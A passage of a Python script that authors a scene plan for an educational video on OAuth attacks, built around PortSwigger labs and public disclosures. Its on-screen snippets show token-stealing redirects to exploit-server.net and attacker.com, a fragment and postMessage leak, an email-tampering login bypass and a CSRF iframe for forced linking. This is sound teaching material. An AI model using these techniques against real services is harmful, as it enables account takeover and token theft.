#!/usr/bin/env python3
"""Authoring source for stage-plan-oauth.json (scene-compiler v3 / 3b1b standard).

Design contract (references/scene-compiler.md, updated):
  * every concept gets its own dedicated, animated scene built around a physical
    METAPHOR (tokens as objects on a path, gates URLs slip through, padlocks
    snapping onto handoffs, envelopes with stamps);
  * the OAuth Dance appears exactly twice: its build (block 3) and the recap
    (block 15) — connective tissue, never the default stage;
  * stage text is ONLY concrete material named by the block's VISUAL line
    (payloads, URLs, years, publication names, statuses). Spoken narration is
    banned from the stage and lives in the caption rail only.

`stage-plan-oauth.json` is generated from this file:
    python3 tools/author_plan_v2.py
"""
from __future__ import annotations

import json
import re
from pathlib import Path

from research_sources import *  # noqa: F401,F403  (provenance ledger)

HERE = Path(__file__).resolve().parent.parent
SCRIPT = "../portswigger-series/scripts/oauth/script.md"


def A(kind, aid, x, y, w, h, **kw):
    """actor helper — coordinates are local to the 1700x610 stage."""
    d = {"id": aid, "kind": kind, "x": x, "y": y, "w": w, "h": h}
    d.update(kw)
    return d


def L(a, b, **kw):
    d = {"from": a, "to": b}
    d.update(kw)
    return d


DANCE_NODES = ["User", "Client app", "OAuth provider", "Consent", "Token", "Client uses token"]

blocks = []

# 01 --------------------------------------------------------------------------
blocks.append({
 "part": 1,
 "zone": "FULL",
 "name": "Cold open: signing in as Carlos with your own OAuth token",
 "metaphor": "The real lab card and blog login sit above the four captured messages: the authorization request, the 302 with the token in the fragment, the intercepted POST /authenticate body (email edited, token boxed) and the session page that opens as carlos.",
 "visual_identity": "lab card / login browser / auth request / 302 / authenticate body / session",
 "elements": [
  {
   "id": "lab",
   "type": "ArticleCard",
   "slot": "e00",
   "data": {
    "source": "PortSwigger",
    "date": "APPRENTICE",
    "kicker": "WEB SECURITY ACADEMY",
    "headline": "Lab: Authentication bypass via OAuth implicit flow",
    "body": [
     "This lab uses an OAuth service to allow users to log in with their social media account."
    ]
   },
   "focus": [
    {
     "t": "masthead",
     "when": "portswigger lab card authentication bypass",
     "act": "reveal"
    },
    {
     "t": "date",
     "when": "apprentice difficulty",
     "act": "reveal"
    },
    {
     "t": "kicker",
     "when": "web security academy",
     "act": "reveal"
    },
    {
     "t": "headline",
     "when": "authentication bypass oauth implicit flow lab",
     "act": "reveal"
    },
    {
     "t": "body.0",
     "when": "lab uses oauth service social media account",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "login",
   "type": "BrowserScreen",
   "slot": "e01",
   "data": {
    "url": "https://LAB-ID.web-security-academy.net/my-account",
    "pageTitle": "My Account",
    "page": [
     "Log in with social media",
     "Username   wiener"
    ],
    "pageTag": "wiener:peter"
   },
   "focus": [
    {
     "t": "url",
     "when": "log in with social media blog page",
     "act": "reveal"
    },
    {
     "t": "page.0",
     "when": "my account login page username",
     "act": "reveal"
    },
    {
     "t": "page.1",
     "when": "sign in legitimately as wiener",
     "act": "reveal"
    },
    {
     "t": "pageTag",
     "when": "wiener peter credentials",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "authreq",
   "type": "CodePanel",
   "slot": "e02",
   "data": {
    "title": "GET /auth",
    "language": "http",
    "lines": [
     "GET /auth?client_id=...&response_type=token",
     "  &redirect_uri=https://LAB-ID.web-security-academy.net",
     "  &scope=openid%20profile%20email"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "line.0",
     "when": "response type token scope openid",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "authres",
   "type": "CodePanel",
   "slot": "e03",
   "data": {
    "title": "302",
    "language": "http",
    "lines": [
     "HTTP/1.1 302 Found",
     "Location: https://LAB-ID.web-security-academy.net",
     "  /oauth-callback#access_token=eyJ..."
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "line.0",
     "when": "callback set cookie",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "body",
   "type": "CodePanel",
   "slot": "e04",
   "data": {
    "title": "POST /authenticate",
    "language": "json",
    "lines": [
     "{\"email\": \"wiener@normal-user.net\",",
     "\"username\": \"wiener\",",
     "\"token\": \"4f9c8a...\"}"
    ],
    "reveal": True,
    "boxed": "email"
   },
   "focus": [
    {
     "t": "line.0",
     "when": "valid oauth token untouched",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "session",
   "type": "CodePanel",
   "slot": "e05",
   "data": {
    "title": "GET /my-account",
    "language": "http",
    "lines": [
     "GET /my-account",
     "200 OK",
     "Signed in as: carlos"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "line.0",
     "when": "signed in as carlos",
     "act": "reveal"
    }
   ]
  }
 ],
 "plan_sources": [S_LAB_IMPLICIT]
})

# 02 --------------------------------------------------------------------------
blocks.append({
 "part": 1,
 "zone": "FULL",
 "name": "Real-world impact: Booking.com, Azure AD nOAuth, and Grammarly",
 "metaphor": "Three disclosure columns: each real article card sits above its attack chain, so the page that reported the flaw and the message chain that exploited it are on screen together.",
 "visual_identity": "three article facsimiles + three attack-chain panels",
 "elements": [
  {
   "id": "booking",
   "type": "ArticleCard",
   "slot": "f00",
   "data": {
    "source": "Salt Labs",
    "date": "2 March 2023",
    "kicker": "OAUTH RESEARCH",
    "headline": "Traveling with OAuth — Account Takeover on Booking.com",
    "body": [
     "I was able to chain together three different security issues, which I will explain in detail, to enable full account takeover at Booking.com.",
     "Security gap 1 — not allowing a unique path.",
     "Security gap 2 — open redirection."
    ]
   },
   "focus": [
    {
     "t": "masthead",
     "when": "salt labs booking article",
     "act": "reveal"
    },
    {
     "t": "date",
     "when": "march two thousand twenty three",
     "act": "reveal"
    },
    {
     "t": "kicker",
     "when": "oauth research kicker",
     "act": "reveal"
    },
    {
     "t": "headline",
     "when": "traveling with oauth account takeover booking",
     "act": "reveal"
    },
    {
     "t": "body.0",
     "when": "chain together three different security issues",
     "act": "reveal"
    },
    {
     "t": "body.1",
     "when": "security gap one unique path",
     "act": "reveal"
    },
    {
     "t": "body.2",
     "when": "security gap two open redirection",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "noauth",
   "type": "ArticleCard",
   "slot": "f01",
   "data": {
    "source": "Descope",
    "date": "20 June 2023",
    "kicker": "COMPANY UPDATES",
    "headline": "nOAuth: How Microsoft OAuth Misconfiguration Can Lead to Full Account Takeover",
    "body": [
     "the email claim is both mutable and unverified",
     "merging user accounts results in full account takeover"
    ]
   },
   "focus": [
    {
     "t": "masthead",
     "when": "descope documented noauth",
     "act": "reveal"
    },
    {
     "t": "date",
     "when": "june two thousand twenty three",
     "act": "reveal"
    },
    {
     "t": "kicker",
     "when": "company updates",
     "act": "reveal"
    },
    {
     "t": "headline",
     "when": "noauth microsoft oauth misconfiguration",
     "act": "reveal"
    },
    {
     "t": "body.0",
     "when": "email claim mutable and unverified azure ad",
     "act": "reveal"
    },
    {
     "t": "body.1",
     "when": "merging user accounts full account takeover",
     "act": "reveal"
    },
    {
     "t": "body.2",
     "when": "never trusted or used as an identifier",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "grammarly",
   "type": "ArticleCard",
   "slot": "f02",
   "data": {
    "source": "Salt Labs",
    "date": "24 October 2023",
    "kicker": "OAUTH RESEARCH",
    "headline": "Oh-Auth — Abusing OAuth to take over millions of accounts",
    "body": [
     "Hackers could take over millions of accounts on Grammarly, Vidio and Bukalapak.",
     "The outcome of this research impacted hundreds of millions of users.",
     "it is the responsibility of the developer to verify the access token"
    ]
   },
   "focus": [
    {
     "t": "masthead",
     "when": "october salt labs grammarly",
     "act": "reveal"
    },
    {
     "t": "date",
     "when": "october two thousand twenty three",
     "act": "reveal"
    },
    {
     "t": "kicker",
     "when": "oauth research",
     "act": "reveal"
    },
    {
     "t": "headline",
     "when": "oh auth abusing oauth millions accounts",
     "act": "reveal"
    },
    {
     "t": "body.0",
     "when": "grammarly vidio bukalapak accounts",
     "act": "reveal"
    },
    {
     "t": "body.1",
     "when": "hundreds of millions of users",
     "act": "reveal"
    },
    {
     "t": "body.2",
     "when": "developer verify the access token",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "chain-booking",
   "type": "CodePanel",
   "slot": "f10",
   "data": {
    "title": "three gaps",
    "language": "http",
    "lines": [
     "redirect_uri=https://account.booking.com/",
     "  oauth2/authorize?.../settings/oauth_callback",
     "response_type=code, token",
     "#code=...&token=... -> attacker.com"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "line.0",
     "when": "change response type code token",
     "act": "reveal"
    },
    {
     "t": "line.1",
     "when": "hash fragment attacker dot com",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "chain-noauth",
   "type": "CodePanel",
   "slot": "f11",
   "data": {
    "title": "nOAuth",
    "language": "json",
    "lines": [
     "sub: attacker object id",
     "email: omer@descope.com",
     "tenant: l33th4x0r.onmicrosoft.com",
     "merge by email -> victim session"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "line.0",
     "when": "attacker tenant microsoft",
     "act": "reveal"
    },
    {
     "t": "line.1",
     "when": "hijacked victim accounts matched by email",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "chain-gram",
   "type": "CodePanel",
   "slot": "f12",
   "data": {
    "title": "token replay",
    "language": "http",
    "lines": [
     "token minted for app 92356 (Vidio)",
     "GET /me (Grammarly) Authorization: Bearer",
     "200 OK -> victim profile",
     "no audience check"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "line.0",
     "when": "exposing hundreds of millions accounts",
     "act": "reveal"
    },
    {
     "t": "line.1",
     "when": "no audience check app id",
     "act": "reveal"
    }
   ]
  }
 ],
 "plan_sources": [S_BOOK, S_DESCOPE, S_MSRC, S_SALT_GRAM]
})

# 03 --------------------------------------------------------------------------
blocks.append({
    "part": 1, "zone": "L/R SPLIT",
    "name": "Building The OAuth Dance and the hotel valet key",
    "metaphor": "The Dance is assembled once, left to right, on a top rail; below it a valet keyring lays out a limited key beside a blocked key, and the calendar app's scoped request is pinned as a receipt.",
    "visual_identity": "assembly rail / valet keyring / scoped API receipt",
    "elements": [
        {
            "id": "dance", "type": "DanceBand", "slot": "rail",
            "data": {"title": "The OAuth Dance", "nodes": DANCE_NODES, "flaws": [], "ordered": True},
            "focus": [{"t": f"node.{i}", "when": w, "act": "build"} for i, w in enumerate(
                ["user begins", "client app", "oauth provider bounce", "consent approve",
                 "token issue limited", "client uses token read approved"])],
        },
        {
            "id": "valet", "type": "MetaphorScene", "slot": "leftbottom",
            "data": {
                "layout": "keyring",
                "actors": [
                    A("key", "key", -150, -40, 400, 150,
                      label="Hotel Valet Key", sub="Ignition + Front Seat", tone="mint"),
                    A("tag", "ring", 170, -110, 240, 52, label="master house keyring", tone="muted"),
                    A("lock", "blocked", 170, 30, 240, 100,
                      label="Glovebox + Trunk", tone="coral"),
                ],
                "links": [L("key", "blocked", tone="muted", dashed=True)],
            },
            "focus": [
                {"t": "actor.key", "when": "hotel valet key ignition front seat unlocks", "act": "slide"},
                {"t": "actor.blocked", "when": "glovebox trunk blocks master keyring", "act": "snap"},
                {"t": "actor.ring", "when": "master house keyring instead password", "act": "pulse"},
            ],
        },
        {
            "id": "request", "type": "CodePanel", "slot": "rightbottom",
            "data": {"title": "GET /api/contacts", "language": "",
                     "lines": ["scope=contacts.readonly", "Authorization: Bearer ***"],
                     "boxed": "Authorization"},
            "focus": [
                {"t": "line.0", "when": "scope contacts readonly calendar app requesting"},
                {"t": "line.1", "when": "api contacts authorization bearer token"},
            ],
        },
    ],
})

# 04 --------------------------------------------------------------------------
blocks.append({
    "part": 1, "zone": "LOWER THIRD",
    "name": "Authorization versus authentication confusion",
    "metaphor": "An identity-card slot rejects the valet key: the access token slides in and jams, red; a signed OIDC identity card fits and clicks green, while the root-flaw plate locks along the bottom.",
    "visual_identity": "badge reader / key that will not fit / signed ID card",
    "elements": [{
        "id": "reader", "type": "MetaphorScene", "slot": "full",
        "data": {
            "layout": "slot",
            "actors": [
                A("tag", "dance", 0, -278, 340, 44, label="The OAuth Dance", tone="muted"),
                A("token", "key", -420, 40, 300, 110,
                  label="Access Token", sub='opaque string: "what may be accessed"', tone="amber"),
                A("gate", "slot", 0, -30, 420, 280,
                  label="Identity Card", sub='"who is at the keyboard"', tone="coral"),
                A("badge", "id", 420, 40, 360, 160,
                  label="OpenID Connect (OIDC) Signed ID Token", sub="ID Token", tone="mint"),
                A("banner", "flaw", 0, 205, 1520, 60,
                  label="Root flaw: treating a delegated permission ticket as proof of user identity",
                  tone="coral"),
            ],
            "links": [L("key", "slot", tone="coral", label="Token -> Client uses token")],
        },
        "focus": [
            {"t": "actor.key", "when": "authorization access token opaque what accessed unlock", "act": "slide"},
            {"t": "actor.slot", "when": "authentication proves identity badge slot fails fit", "act": "reject"},
            {"t": "actor.id", "when": "openid connect oidc signed id token identity", "act": "snap"},
            {"t": "actor.flaw", "when": "root flaw permission ticket identity log in", "act": "stamp"},
        ],
    }],
})

# 05 --------------------------------------------------------------------------
blocks.append({
    "part": 2, "zone": "L/R SPLIT",
    "name": "Implicit flow versus Authorization Code + PKCE",
    "metaphor": "Two delivery lanes: on the left a live access token rides an open glass conveyor through the browser's URL fragment; on the right a coat-check counter trades a one-time ticket for a secret PIN behind a private server door.",
    "visual_identity": "glass conveyor vs coat-check counter",
    "elements": [{
        "id": "lanes", "type": "MetaphorScene", "slot": "full",
        "data": {
            "layout": "lanes",
            "actors": [
                A("browser", "implicit", -430, -120, 720, 240,
                  url="/callback#access_token=ey...",
                  title="Implicit Flow: response_type=token",
                  lines=["access_token", "location.hash", "page JavaScript"]),
                A("tag", "provider", -430, -272, 300, 44,
                  label="OAuth provider", tone="muted"),
                A("token", "live", -430, 55, 300, 90,
                  label="access_token", sub="#access_token=ey...", tone="amber"),
                A("tag", "frag", -430, 165, 380, 50,
                  label="browser URL fragment", tone="coral"),
                A("card", "pkce", 400, -120, 560, 220,
                  title="Authorization Code + PKCE",
                  lines=["response_type=code",
                         "code_challenge = SHA256(code_verifier)"], tone="mint"),
                A("token", "ticket", 0, 70, 240, 80,
                  label="?code=8b2f", sub="claim ticket", tone="mint"),
                A("gate", "door", 380, 130, 300, 150,
                  label="POST /token", sub="server-to-server", tone="mint"),
                A("card", "server", 700, 80, 220, 180,
                  title="server-to-server",
                  lines=["code + client_secret", "+ code_verifier"], tone="mint"),
            ],
            "links": [L("ticket", "door", tone="mint"), L("door", "server", tone="mint")],
        },
        "focus": [
            {"t": "actor.implicit", "when": "implicit flow response type token browser fragment", "act": "pulse"},
            {"t": "actor.live", "when": "live access token url fragment javascript reads", "act": "travel"},
            {"t": "actor.frag", "when": "hash symbol scripts redirects fragment leak", "act": "pulse"},
            {"t": "actor.pkce", "when": "authorization code pkce challenge sha256 verifier", "act": "slide"},
            {"t": "actor.ticket", "when": "browser carries one-time code ticket 8b2f", "act": "travel"},
            {"t": "actor.door", "when": "server trades private back channel post token", "act": "open"},
            {"t": "actor.server", "when": "client secret code verifier exchange server", "act": "stamp"},
        ],
    }],
})

# 06 --------------------------------------------------------------------------
blocks.append({
 "part": 2,
 "zone": "L/R SPLIT",
 "name": "Walkthrough: Authentication bypass via OAuth implicit flow",
 "metaphor": "The lab card anchors the walkthrough; the proxy history, the authorization request, the Repeater body, the 302 and the backend check are all staged at once, each beat lifting one more line.",
 "visual_identity": "lab card / proxy rows / auth request / repeater body / 302 / backend",
 "elements": [
  {
   "id": "lab",
   "type": "ArticleCard",
   "slot": "e00",
   "data": {
    "source": "PortSwigger",
    "date": "APPRENTICE",
    "kicker": "WEB SECURITY ACADEMY",
    "headline": "Lab: Authentication bypass via OAuth implicit flow",
    "body": [
     "You can log in with your own social media account using the following credentials: wiener:peter"
    ]
   },
   "focus": [
    {
     "t": "masthead",
     "when": "portswigger lab walkthrough",
     "act": "reveal"
    },
    {
     "t": "date",
     "when": "apprentice difficulty",
     "act": "reveal"
    },
    {
     "t": "kicker",
     "when": "web security academy",
     "act": "reveal"
    },
    {
     "t": "headline",
     "when": "authentication bypass implicit flow lab",
     "act": "reveal"
    },
    {
     "t": "body.0",
     "when": "step one open my account",
     "act": "reveal"
    },
    {
     "t": "body.1",
     "when": "sign in with wiener and peter",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "proxy",
   "type": "StatusTable",
   "slot": "e01",
   "data": {
    "caption": "proxy · HTTP history",
    "rows": [
     {
      "method": "GET",
      "path": "/auth?client_id=...",
      "status": "302",
      "note": "#access_token in fragment"
     },
     {
      "method": "GET",
      "path": "/me",
      "status": "200",
      "note": "provider userinfo"
     },
     {
      "method": "POST",
      "path": "/authenticate",
      "status": "302",
      "note": "JSON body"
     },
     {
      "method": "GET",
      "path": "/my-account",
      "status": "200",
      "note": "session cookie"
     }
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "title",
     "when": "burp proxy http history",
     "act": "reveal"
    },
    {
     "t": "caption",
     "when": "step two inspect proxy",
     "act": "reveal"
    },
    {
     "t": "row.0",
     "when": "get auth response type token",
     "act": "reveal"
    },
    {
     "t": "row.1",
     "when": "callback calls slash me",
     "act": "reveal"
    },
    {
     "t": "row.2",
     "when": "post slash authenticate backend",
     "act": "reveal"
    },
    {
     "t": "row.3",
     "when": "my account session cookie",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "authreq",
   "type": "CodePanel",
   "slot": "e02",
   "data": {
    "title": "GET /auth",
    "language": "http",
    "lines": [
     "GET /auth?client_id=...&response_type=token",
     "  &redirect_uri=https://LAB-ID.web-security-academy.net",
     "  &scope=openid%20profile%20email"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "line.0",
     "when": "callback reads access token",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "tamper",
   "type": "CodePanel",
   "slot": "e03",
   "data": {
    "title": "POST /authenticate · Repeater",
    "language": "json",
    "lines": [
     "{\"email\": \"carlos@carlos-montoya.net\",",
     "\"username\": \"wiener\",",
     "\"token\": \"4f9c8a...\"}"
    ],
    "reveal": True,
    "boxed": "email"
   },
   "focus": [
    {
     "t": "line.0",
     "when": "change email to carlos carlos montoya",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "cookie",
   "type": "CodePanel",
   "slot": "e04",
   "data": {
    "title": "302 Found",
    "language": "http",
    "lines": [
     "HTTP/1.1 302 Found",
     "Set-Cookie: ***",
     "Signed in as: carlos"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "line.0",
     "when": "solves the lab",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "backend",
   "type": "CodePanel",
   "slot": "e05",
   "data": {
    "title": "backend",
    "language": "js",
    "lines": [
     "provider.validToken(req.body.token)",
     "  -> true",
     "createSession(req.body.email)"
    ],
    "reveal": True,
    "footer": "LAB SOLVED"
   },
   "focus": [
    {
     "t": "line.0",
     "when": "create session email carlos",
     "act": "reveal"
    }
   ]
  }
 ],
 "plan_sources": [S_LAB_IMPLICIT]
})

# 07 --------------------------------------------------------------------------
blocks.append({
    "part": 2, "zone": "QUIZ CARD",
    "name": "Quiz 1: Spotting cross-client token replay",
    "metaphor": "A full-frame quiz card; the correct answer is the replay of a real token minted for a throwaway social app.",
    "visual_identity": "quiz board (replay question)",
    "elements": [{
        "id": "quiz", "type": "QuizCard", "slot": "full",
        "data": {
            "question": "A developer fixes that endpoint so the browser sends ONLY the OAuth access_token. The backend now calls the provider's /userinfo API itself, reads the verified email returned by the provider, and logs that user in—without checking which client_id (audience) the token was minted for. How can an attacker still hijack a victim's account?",
            "options": [
                "1) Impossible, because the email now comes directly from the provider over TLS",
                '2) Register a separate attacker app ("Daily Horoscope — Sign in with Social"), get the victim to authorize it, and replay that valid access_token to the target app',
                "3) Forge a random string as access_token so /userinfo defaults to admin",
            ],
            "answer": 1,
        },
        "focus": [
            {"t": "question", "when": "backend access token userinfo email client_id audience", "act": "hold"},
            {"t": "option.0", "when": "impossible email provider tls", "act": "reveal"},
            {"t": "option.1", "when": "attacker app daily horoscope authorize replay target app", "act": "answer"},
            {"t": "option.2", "when": "forge random string userinfo admin", "act": "reveal"},
        ],
    }],
})

# 08 --------------------------------------------------------------------------
blocks.append({
 "part": 3,
 "zone": "L/R SPLIT",
 "name": "redirect_uri bypasses, Referer leaks, and fragment-preserving redirects",
 "metaphor": "Three real lab cards stand over the request they describe: the full authorization URL, the bypass probes with their leaked artifacts, and the fragment/postMessage panel that carries the token out.",
 "visual_identity": "three lab cards / full auth URL / bypass probes / fragment+postMessage",
 "elements": [
  {
   "id": "lab",
   "type": "ArticleCard",
   "slot": "f00",
   "data": {
    "source": "PortSwigger",
    "date": "PRACTITIONER",
    "kicker": "WEB SECURITY ACADEMY",
    "headline": "Lab: OAuth account hijacking via redirect_uri",
    "body": [
     "A misconfiguration by the OAuth provider makes it possible for an attacker to steal authorization codes associated with other users' accounts."
    ]
   },
   "focus": [
    {
     "t": "masthead",
     "when": "portswigger oauth account hijacking lab",
     "act": "reveal"
    },
    {
     "t": "date",
     "when": "practitioner difficulty",
     "act": "reveal"
    },
    {
     "t": "kicker",
     "when": "web security academy",
     "act": "reveal"
    },
    {
     "t": "headline",
     "when": "account hijacking via redirect uri",
     "act": "reveal"
    },
    {
     "t": "body.0",
     "when": "provider accepts any external redirect uri",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "authurl",
   "type": "CodePanel",
   "slot": "f10",
   "data": {
    "title": "GET /auth",
    "language": "http",
    "lines": [
     "GET /auth?client_id=YOUR-LAB-CLIENT-ID",
     "  &redirect_uri=https://YOUR-LAB-ID.web-security-academy.net",
     "  /oauth-callback/../post/next?path=",
     "  https://exploit-server.net/exploit"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "title",
     "when": "redirect uri validation token delivery",
     "act": "reveal"
    },
    {
     "t": "lang",
     "when": "client id lab",
     "act": "reveal"
    },
    {
     "t": "line.0",
     "when": "dot-dot-slash path traversal",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "open",
   "type": "ArticleCard",
   "slot": "f01",
   "data": {
    "source": "PortSwigger",
    "date": "OAUTH AUTHENTICATION",
    "kicker": "WEB SECURITY ACADEMY",
    "headline": "Lab: Stealing OAuth access tokens via an open redirect",
    "body": [
     "Flawed validation by the OAuth service makes it possible for an attacker to leak access tokens to arbitrary pages on the client application."
    ]
   },
   "focus": [
    {
     "t": "masthead",
     "when": "stealing access tokens open redirect lab",
     "act": "reveal"
    },
    {
     "t": "date",
     "when": "oauth authentication",
     "act": "reveal"
    },
    {
     "t": "kicker",
     "when": "web security academy",
     "act": "reveal"
    },
    {
     "t": "headline",
     "when": "open redirect lab",
     "act": "reveal"
    },
    {
     "t": "body.0",
     "when": "flawed validation leak access tokens",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "probes",
   "type": "CodePanel",
   "slot": "f11",
   "data": {
    "title": "bypass probes",
    "language": "http",
    "lines": [
     "https://client.app.attacker.test  (prefix)",
     "https://evil.client.app  (wildcard)",
     "/oauth-callback/../post?postId=1  (traversal)",
     "?code= leaked in Referer + history"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "title",
     "when": "loose prefix checks client dot app attacker",
     "act": "reveal"
    },
    {
     "t": "lang",
     "when": "wildcard subdomain allowlist",
     "act": "reveal"
    },
    {
     "t": "line.0",
     "when": "post id traversal open redirect",
     "act": "reveal"
    },
    {
     "t": "line.1",
     "when": "referer header browser history",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "proxy",
   "type": "ArticleCard",
   "slot": "f02",
   "data": {
    "source": "PortSwigger",
    "date": "EXPERT",
    "kicker": "WEB SECURITY ACADEMY",
    "headline": "Lab: Stealing OAuth access tokens via a proxy page",
    "body": [
     "identify a secondary vulnerability in the client application and use this as a proxy to steal an access token for the admin user's account"
    ]
   },
   "focus": [
    {
     "t": "masthead",
     "when": "proxy page lab stealing tokens",
     "act": "reveal"
    },
    {
     "t": "date",
     "when": "expert difficulty",
     "act": "reveal"
    },
    {
     "t": "kicker",
     "when": "web security academy",
     "act": "reveal"
    },
    {
     "t": "headline",
     "when": "secondary vulnerability proxy",
     "act": "reveal"
    },
    {
     "t": "body.0",
     "when": "admin user access token",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "frag",
   "type": "CodePanel",
   "slot": "f12",
   "data": {
    "title": "fragment + postMessage",
    "language": "js",
    "lines": [
     "HTTP/1.1 302 Found",
     "Location: https://exploit-server.net/#access_token=eyJ...",
     "window.location = '/?'+document.location.hash.substr(1)",
     "parent.postMessage(location.href, '*')"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "title",
     "when": "three zero two open redirects preserve hash",
     "act": "reveal"
    },
    {
     "t": "lang",
     "when": "location dot hash",
     "act": "reveal"
    },
    {
     "t": "line.0",
     "when": "wildcard postmessage iframe",
     "act": "reveal"
    }
   ]
  }
 ],
 "plan_sources": [S_LAB_REDIRECT, S_LAB_OPENREDIR, S_LAB_PROXY]
})

# 09 --------------------------------------------------------------------------
blocks.append({
 "part": 3,
 "zone": "L/R SPLIT",
 "name": "Account takeover patterns: subdomain takeover, unverified email, and forced linking",
 "metaphor": "Three columns carry the three patterns: the forced-linking lab card, the Descope quote, and the Azure claim table; under them the dangling CNAME allowlist, the state-less linking request and the iframe that binds the attacker's profile to the admin.",
 "visual_identity": "lab card / descope quote / claim table / CNAME allowlist / linking request / iframe",
 "elements": [
  {
   "id": "lab",
   "type": "ArticleCard",
   "slot": "f00",
   "data": {
    "source": "PortSwigger",
    "date": "PRACTITIONER",
    "kicker": "WEB SECURITY ACADEMY",
    "headline": "Lab: Forced OAuth profile linking",
    "body": [
     "To solve the lab, use a CSRF attack to attach your own social media profile to the admin user's account on the blog website."
    ]
   },
   "focus": [
    {
     "t": "masthead",
     "when": "portswigger forced oauth profile linking",
     "act": "reveal"
    },
    {
     "t": "date",
     "when": "practitioner difficulty",
     "act": "reveal"
    },
    {
     "t": "kicker",
     "when": "web security academy",
     "act": "reveal"
    },
    {
     "t": "headline",
     "when": "forced oauth profile linking lab",
     "act": "reveal"
    },
    {
     "t": "body.0",
     "when": "csrf attack attach social media profile",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "quote",
   "type": "QuoteBanner",
   "slot": "f01",
   "data": {
    "kicker": "nOAuth",
    "quote": "In Microsoft Azure AD, the email claim is both mutable and unverified so it should never be trusted or used as an identifier.",
    "attribution": "Omer Cohen · Descope, 20 June 2023"
   },
   "focus": [
    {
     "t": "quote",
     "when": "trusting email claim without verifying ownership",
     "act": "reveal"
    },
    {
     "t": "attribution",
     "when": "unverified email provider lets users set",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "claim",
   "type": "FieldTable",
   "slot": "f02",
   "data": {
    "title": "azure claim",
    "rows": [
     {
      "key": "sub",
      "value": "00000000-0000-0000-0000-000000000000",
      "note": "attacker object id"
     },
     {
      "key": "email",
      "value": "omer@descope.com",
      "note": "mutable, unverified"
     },
     {
      "key": "tenant",
      "value": "l33th4x0r.onmicrosoft.com",
      "note": "attacker-controlled tenant"
     },
     {
      "key": "iss",
      "value": "https://sts.windows.net/",
      "note": "issuer, not the identifier"
     },
     {
      "key": "merge",
      "value": "find user by email -> victim session",
      "note": "auto-merge by email"
     }
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "title",
     "when": "second trusting the email claim",
     "act": "reveal"
    },
    {
     "t": "row.0",
     "when": "attacker object id sub claim",
     "act": "reveal"
    },
    {
     "t": "row.1",
     "when": "omer at descope mutable unverified",
     "act": "reveal"
    },
    {
     "t": "row.2",
     "when": "attacker tenant l33th4x0r",
     "act": "reveal"
    },
    {
     "t": "row.3",
     "when": "issuer not the identifier",
     "act": "reveal"
    },
    {
     "t": "row.4",
     "when": "auto merges logins by email",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "dns",
   "type": "CodePanel",
   "slot": "f10",
   "data": {
    "title": "redirect_uri allowlist",
    "language": "dns",
    "lines": [
     "*.company.com  # wildcard",
     "CNAME old-promo.company.com",
     "  -> unclaimed cloud app",
     "GET /oauth-callback?code=..."
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "title",
     "when": "subdomain takeover allowlist wildcard",
     "act": "reveal"
    },
    {
     "t": "lang",
     "when": "retired promo subdomain dns cname",
     "act": "reveal"
    },
    {
     "t": "line.0",
     "when": "claiming abandoned cloud resource",
     "act": "reveal"
    },
    {
     "t": "line.1",
     "when": "code catcher callback",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "link",
   "type": "CodePanel",
   "slot": "f11",
   "data": {
    "title": "GET /oauth-linking",
    "language": "http",
    "lines": [
     "GET /oauth-linking?code=attacker_code",
     "state: (missing)",
     "Cookie: ***",
     "drop the request -> code stays valid"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "title",
     "when": "third missing state enables csrf",
     "act": "reveal"
    },
    {
     "t": "lang",
     "when": "slash oauth-linking code",
     "act": "reveal"
    },
    {
     "t": "line.0",
     "when": "state parameter missing",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "iframe",
   "type": "CodePanel",
   "slot": "f12",
   "data": {
    "title": "iframe delivery",
    "language": "html",
    "lines": [
     "<iframe src=\"/oauth-linking?code=attacker_code\">",
     "admin profile -> attacker social login",
     "Signed in as: admin",
     "LAB SOLVED"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "title",
     "when": "dropping code into admin hidden iframe",
     "act": "reveal"
    },
    {
     "t": "lang",
     "when": "binds social login administrator",
     "act": "reveal"
    },
    {
     "t": "line.0",
     "when": "signed in as admin",
     "act": "reveal"
    }
   ]
  }
 ],
 "plan_sources": [S_LAB_LINK, S_DESCOPE]
})

# 10 --------------------------------------------------------------------------
blocks.append({
 "part": 3,
 "zone": "LOWER THIRD",
 "name": "Provider-side surface: SSRF via OpenID dynamic client registration",
 "metaphor": "The lab card and discovery document sit above the registration request that plants the internal logo_uri, the /client/logo fetch that triggers it, and the metadata response carrying the IAM keys back out as the client logo.",
